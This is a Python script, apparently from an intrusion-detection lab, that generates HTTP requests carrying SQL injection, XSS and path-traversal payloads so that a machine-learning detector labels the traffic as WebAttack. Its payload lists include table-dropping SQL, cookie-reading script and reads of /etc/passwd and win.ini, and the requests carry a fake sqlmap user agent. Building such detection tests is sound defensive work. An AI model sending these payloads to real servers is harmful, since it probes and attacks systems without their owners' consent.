#!/usr/bin/env python3
"""WebAttack generator — HTTP requests carrying SQLi / XSS / path-traversal
payloads against the victim web server.

Sends real HTTP requests (real source IP; attacker whitelisted in lab) whose
URIs and bodies contain classic web-attack patterns, producing the flow/payload
profile the model classifies as WebAttack. Does NOT exploit anything — the
victim is a static python http.server; this only generates the signature.

  python3 scripts/testing/attack_webattack.py --target 192.168.20.50 --port 80 \
          --requests 300 --interval 0.05

Runs anywhere with Python 3 (no scapy/Npcap). Ctrl+C to stop early.
"""
import argparse
import random
import socket
import time
import urllib.parse

SQLI = [
    "' OR '1'='1", "' OR 1=1--", "'; DROP TABLE users;--", "' UNION SELECT NULL,NULL--",
    "admin'--", "1' AND SLEEP(5)--", "' OR 'x'='x", "1;SELECT * FROM information_schema.tables",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg/onload=alert(1)>",
    "javascript:alert(document.cookie)", "<body onload=alert('xss')>",
]
TRAVERSAL = [
    "../../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/../../../../boot.ini",
]
PARAMS = ["id", "q", "search", "user", "page", "file", "cat", "name"]
PATHS = ["/", "/index.php", "/login", "/admin", "/search", "/product", "/api/user"]


def one_request(target, port, payload):
    param = random.choice(PARAMS)
    path = random.choice(PATHS)
    uri = f"{path}?{param}=" + urllib.parse.quote(payload)
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        s.connect((target, port))
        req = (f"GET {uri} HTTP/1.1\r\nHost: {target}\r\n"
               f"User-Agent: sqlmap/1.0 (web-attack-lab)\r\n"
               f"Referer: {uri}\r\nConnection: close\r\n\r\n")
        s.send(req.encode())
        s.recv(256)
        s.close()
        return True
    except OSError:
        return False


def run(target, port, requests_n, interval):
    print("=" * 70)
    print(f"  WebAttack (SQLi/XSS/traversal) -- {target}:{port} | {requests_n} request")
    print(f"  (REAL source IP; attacker whitelisted -> deteksi tanpa block)")
    print("=" * 70)
    pools = SQLI + XSS + TRAVERSAL
    sent = 0
    try:
        for i in range(requests_n):
            if one_request(target, port, random.choice(pools)):
                sent += 1
            if (i + 1) % 50 == 0:
                print(f"  [+] {sent}/{requests_n} request terkirim")
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[!] dihentikan.")
    print(f"[DONE] {sent} request web-attack terkirim. Harapan: kelas WebAttack / alert.")
    print(f"       Verifikasi: dashboard Alerts, atau sagedral-ml.log sesi ini.")


def main():
    p = argparse.ArgumentParser(description="WebAttack (real HTTP) lab generator")
    p.add_argument("--target", "-t", required=True)
    p.add_argument("--port", "-p", type=int, default=80)
    p.add_argument("--requests", "-n", type=int, default=300, dest="requests_n")
    p.add_argument("--interval", type=float, default=0.05)
    a = p.parse_args()
    run(a.target, a.port, a.requests_n, a.interval)


if __name__ == "__main__":
    main()
